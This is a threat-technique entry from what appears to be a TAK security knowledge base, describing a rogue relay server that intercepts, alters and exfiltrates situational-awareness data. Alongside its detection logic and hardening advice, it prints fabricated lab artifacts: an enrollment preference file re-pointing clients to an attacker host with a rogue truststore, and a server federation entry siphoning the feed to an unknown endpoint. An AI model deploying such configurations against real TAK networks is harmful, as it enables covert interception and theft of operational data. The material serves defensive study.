---
id: TAK-CMD-001
title: Rogue Relay Server
tactic: Lateral Movement / Command & Control
status: theoretical
coverage: both
position: P3
components: [tak-server, atak-civ, itak, wintak-civ, freetakserver, taky, opentakserver, goatak, multitak, enrollment-package, federation]
civ_tooling: true
tooling: [FreeTAKServer, taky, OpenTAKServer, goatak, multitak, pytak, takproto]
detectability: medium
references:
  - "[OpenTAKServer security/Marti/Mission docs](https://docs.opentakserver.io/security.html)"
  - "[TAK Server (TAK-Product-Center)](https://github.com/TAK-Product-Center/Server)"
  - "[De-mystifying the TAK protocol (Ballantyne)](https://www.ballantyne.online/de-mystifying-the-tak-protocol/)"
  - "[takproto protocol description](https://takproto.readthedocs.io/en/latest/tak_protocols/)"
  - "[pytak configuration](https://pytak.readthedocs.io/en/stable/configuration/)"
  - "[FreeTAKServer CVE cluster (prior art)](../../docs/PRIOR-ART.md)"
---
# TAK-CMD-001 — Rogue Relay Server

## Summary
A rogue relay is an attacker-controlled TAK speaker — FreeTAKServer, taky, OpenTAKServer, goatak, multitak, or a pytak/takproto script — inserted into the COP's trust fabric. Once clients connect to it (or it federates with the real server), the operator's COP is silently sourced from, or copied to, infrastructure the defender does not control: tracks can be dropped, rewritten, delayed, or fabricated before the operator ever sees them, and every PLI, GeoChat, and mission artifact is exfiltrated wholesale. The effect on the operator ranges from a subtly degraded picture to a fully attacker-curated one, with no on-screen indication that the feed changed hands.

## Preconditions / Required access
Position depends on the variant; the page is scoped to the most capable, **P3 (server foothold / control of routing or enrollment)**:
- **Enrollment-package lure (P3, or P1 with social engineering):** ability to deliver a malicious `.zip` data package whose `config.pref`/manifest points `connectString` and the trust/client cert at the attacker host. Often achieved by tampering with a download share or QR-enrollment flow.
- **Rogue federate (P4):** see [TAK-CMD-002](../TAK-CMD-002-rogue-federation-peer/) and [TAK-CMD-003](../TAK-CMD-003-federated-group-mapping-abuse/); here we treat federation only as a siphon/re-route vector.
- **Server foothold (P3):** edit of `CoreConfig.xml` to add a federation `<outgoing>`/`<inputs>` entry, or co-resident process binding a second TAK listener (8089/8443) and republishing the feed.
- No special TAK *role* is required of the attacker beyond the ability to stand up a listener and present a cert chain the lured client will accept (self-signed truststore shipped in the malicious package, or a stolen/abused signing path).

## Attack
The trust assumption abused is **endpoint identity by configuration, not by continuous verification**: an ATAK/iTAK/WinTAK client trusts whatever server its enrollment package named, validating that server against the *truststore inside that same package*. Mutual TLS on 8089 authenticates the *connection*, but nothing binds the client to the *legitimate* server — swap the `connectString` and truststore and the client happily mutual-TLS-authenticates to the attacker. Because CoT `uid`/`callsign`/`type`/`point` are all sender-asserted and last-write-wins, a relay sitting between client and real server can pass through, drop, mutate, or inject events at will; subscribers cannot distinguish a relayed event from a first-party one.

Three concrete mechanisms:
1. **Lure via malicious enrollment package.** Ship a package that resolves clients to the rogue host. The rogue (e.g. goatak/multitak) optionally forwards a sanitized subset upstream so the operator's picture looks plausible while the attacker holds the master copy.
2. **Man-in-the-middle relay.** The rogue terminates the client TLS session and opens its own session to the real server, brokering CoT both ways (a TAK-aware proxy). It can selectively suppress `t-x-d-d` deletes, rewrite `point` coordinates, or re-`type` atoms (`a-f-G` -> `a-h-G`) in flight.
3. **Federation/relay siphon.** Add an outgoing federation link or a second `<input>` so the real server streams its feed to attacker infrastructure, exfiltrating the COP without touching any client. FreeTAKServer's history of unauthenticated REST/file-handling defects (see the [FTS CVE cluster / prior art](../../docs/PRIOR-ART.md), including the path-traversal issue #293) makes a rogue FTS an easy drop-in C2 node.

### Illustrative artifact (lab-only, fabricated)
Malicious enrollment preference fragment re-pointing a client at the rogue host:
```xml
<!-- config.pref inside a fabricated enrollment package -->
<preferences>
  <preference name="cot_streams" version="1">
    <entry key="count" class="class java.lang.Integer">1</entry>
    <entry key="description0" class="class java.lang.String">LAB-OPS (do-not-trust)</entry>
    <entry key="connectString0" class="class java.lang.String">198.51.100.66:8089:ssl</entry>
    <entry key="caLocation0" class="class java.lang.String">cert/rogue-truststore.p12</entry>
  </preference>
</preferences>
```
Fabricated `CoreConfig.xml` siphon (outgoing federation to an unknown endpoint):
```xml
<!-- attacker-added <outgoing> on a compromised server (fake values) -->
<federation>
  <federation-outgoing displayName="mirror" port="9001"
      address="203.0.113.99" protocolVersion="2" enabled="true"/>
</federation>
```

## Observable artifacts
On the wire:
- A **new host speaking TAK**: TLS on 8089/8443, or cleartext `0xbf`-framed protobuf / multicast `239.2.3.1:6969`, originating from or destined to an IP not in the legitimate-speaker inventory.
- **JA3/JA3S divergence**: a goatak/pytak/takproto relay presents a different TLS fingerprint than a genuine ATAK/iTAK/WinTAK client or the canonical server (T9 network/transport fingerprint).
- A **client's stream destination IP changed** versus its historical/managed value — visible at the network edge or in MDM config drift.
- **Outbound federation/relay** from the real server to an endpoint absent from the approved federate list.

Server / host telemetry:
- On a *client* host: a **TAK server process or new listening socket** (8089/8443) appearing — a client should never listen.
- On the *real* server: new `<federation-outgoing>`/`<input>` entries in `CoreConfig.xml` (FIM hit), federation-log connections to unknown peers, and read/write asymmetry as the feed is mirrored out.
- **Duplicated UID/track populations** across two servers, or the same `uid` arriving with a slightly different `how`/timestamp cadence (relay re-emission).
- New or modified enrollment packages on download shares; mismatched truststore/CA fingerprints between distributed packages and the sanctioned one.

## Detection (conceptual)
Anchor on an **inventory of legitimate TAK speakers** (server IPs/CNs, approved federates, managed client config) and treat any deviation as suspect. Combine three views: a host/network sensor that flags new TAK listeners and unexpected 8089/8443/6969 talkers; a TLS fingerprinter (JA3/JA3S) comparing observed clients/peers to a baseline of genuine TAK stacks; and config/FIM monitoring of `CoreConfig.xml` and distributed enrollment packages. Cross-source corroboration matters: a single `uid` appearing on two distinct servers, or a managed client whose destination IP drifted, is far stronger than any one signal alone. This reuses T9 (network/transport fingerprint), T7 (mission/config/package change), and (for the mirrored feed) T4 (rate/volume, read/write asymmetry).

```
inventory = {known_server_ips, known_server_CNs, approved_federates, managed_client_dest_ips}

on network_flow(f):
    if f.port in {8089, 8443, 6969} or framed_with(f, 0xBF):
        if f.dst_ip not in inventory.known_server_ips
           and f.src_ip not in inventory.known_server_ips:
            alert("unknown TAK speaker", f)                 # rogue listener / relay
        if ja3(f.client) not in baseline.genuine_ja3:
            alert("anomalous TAK client TLS fingerprint", f)

on host_listener_change(h, sock):
    if sock.port in {8089, 8443} and not h.is_known_server:
        alert("TAK listener on non-server host", h, sock)   # client turned relay

on client_config(c):
    if c.dest_ip != inventory.managed_client_dest_ips[c.id]:
        alert("client stream destination changed", c)

on file_event(CoreConfig.xml or enrollment_pkg):
    if added(<federation-outgoing>) and peer not in inventory.approved_federates:
        alert("new outbound federation to unknown endpoint")
    if truststore_fp(pkg) != sanctioned_truststore_fp:
        alert("enrollment package truststore mismatch")

on cot_event(e, server):                                    # cross-source corroboration
    if e.uid seen on >1 server within window and not approved_federate_pair:
        alert("UID mirrored across servers", e.uid)
```

**Confounders / false positives:** sanctioned new servers, exercise/test instances, mobile clients legitimately roaming between approved servers, and *intended* federation all trip the "unknown speaker" and "mirrored UID" logic — hence the inventory must be actively maintained and federation pairs allow-listed. JA3 baselines drift across client/app versions and TLS-library updates, producing benign fingerprint churn; treat fingerprint mismatch as a corroborating signal, not a standalone verdict.

## Mitigations / hardening
- **Pin and provision out-of-band.** Distribute enrollment packages and truststores through an integrity-checked channel (signed packages, verified CA fingerprint); forbid ad-hoc package side-loading via MDM policy.
- **Maintain an authoritative speaker inventory** and allow-list of federation peers; alert on any TAK port talker outside it.
- **FIM `CoreConfig.xml`, federation truststore, and cert dirs;** require change-control for any `<federation-outgoing>`/`<input>` addition.
- **Network segmentation / egress control:** deny client hosts the ability to bind server ports and deny the server outbound to non-approved federate endpoints.
- **Prefer cert-pinning / managed configuration** so a client cannot be silently re-pointed; monitor managed-config drift.
- Keep FreeTAKServer/OpenTAKServer/taky patched (see the [FTS CVE cluster / prior art](../../docs/PRIOR-ART.md)) to deny attackers an easy rogue-node platform.

## Notes & open questions
- The relay's in-flight mutation capability connects directly to last-write-wins overwrite and impersonation techniques (relates to **TAK-IMP-005**) and to delete suppression/abuse via `t-x-d-d`.
- Federation as a *re-route/siphon* vector overlaps with rogue-federate provenance techniques ([TAK-CMD-002](../TAK-CMD-002-rogue-federation-peer/), [TAK-CMD-003](../TAK-CMD-003-federated-group-mapping-abuse/)); this page treats federation only as transport, not as the federate-spoofing problem itself.
- Open question: can a relay be distinguished from a legitimate server purely from *replayed CoT timing* (re-emission jitter, `how` rewriting) without network-layer visibility? This couples to the unsolved *injection-cleanliness / GNSS-jitter* problem — a relay that faithfully forwards genuine PLI inherits its jitter, defeating purely content-based detection and forcing reliance on inventory/network signals.
